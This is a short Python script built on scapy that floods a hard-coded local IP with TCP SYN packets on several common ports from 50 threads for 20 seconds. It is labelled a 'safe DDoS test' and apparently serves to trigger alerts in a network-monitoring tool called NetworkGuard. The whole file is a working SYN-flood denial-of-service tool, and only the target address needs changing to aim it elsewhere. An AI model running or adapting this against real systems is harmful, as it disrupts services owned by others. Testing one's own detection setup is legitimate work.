
import time
from scapy.all import IP, TCP, send
import threading
import random

def send_packets(target_ip, stop_event):
    while not stop_event.is_set():
        try:
            # Send SYN packets to many different ports to make more likely to be captured
            for port in [80, 443, 8080, 22, 3389]:
                pkt = IP(dst=target_ip)/TCP(dport=port, flags="S", sport=random.randint(1024, 65535))
                send(pkt, verbose=0)
        except:
            pass

def test_ddos_safe():
    print("🚨 SAFE DDoS TEST - ONLY TARGETING YOUR OWN COMPUTER")
    print("⚠️ DO NOT USE ON ANY DEVICE YOU DO NOT OWN!")
    print("=" * 80)
    
    # Replace with YOUR computer's Wi-Fi IP
    target_ip = "192.168.1.102"
    duration = 20  # Run for 20 seconds
    num_threads = 50  # 50 threads sending packets like crazy!
    
    print(f"\n🎯 Target: {target_ip}")
    print(f"⏱️  Duration: {duration} seconds")
    print(f"🧵 Threads: {num_threads}")
    print("\nStarting...")
    
    try:
        stop_event = threading.Event()
        threads = []
        
        for i in range(num_threads):
            t = threading.Thread(target=send_packets, args=(target_ip, stop_event))
            t.daemon = True
            t.start()
            threads.append(t)
        
        print(f"🚀 {num_threads} threads running! Sending packets!")
        time.sleep(duration)
        
        stop_event.set()
        
        print(f"\n✅ Done! Check NetworkGuard Menaces page!")
        
    except KeyboardInterrupt:
        print("\n⚠️ Stopped by user!")
    except Exception as e:
        print(f"\n❌ Error: {e}")

if __name__ == "__main__":
    test_ddos_safe()
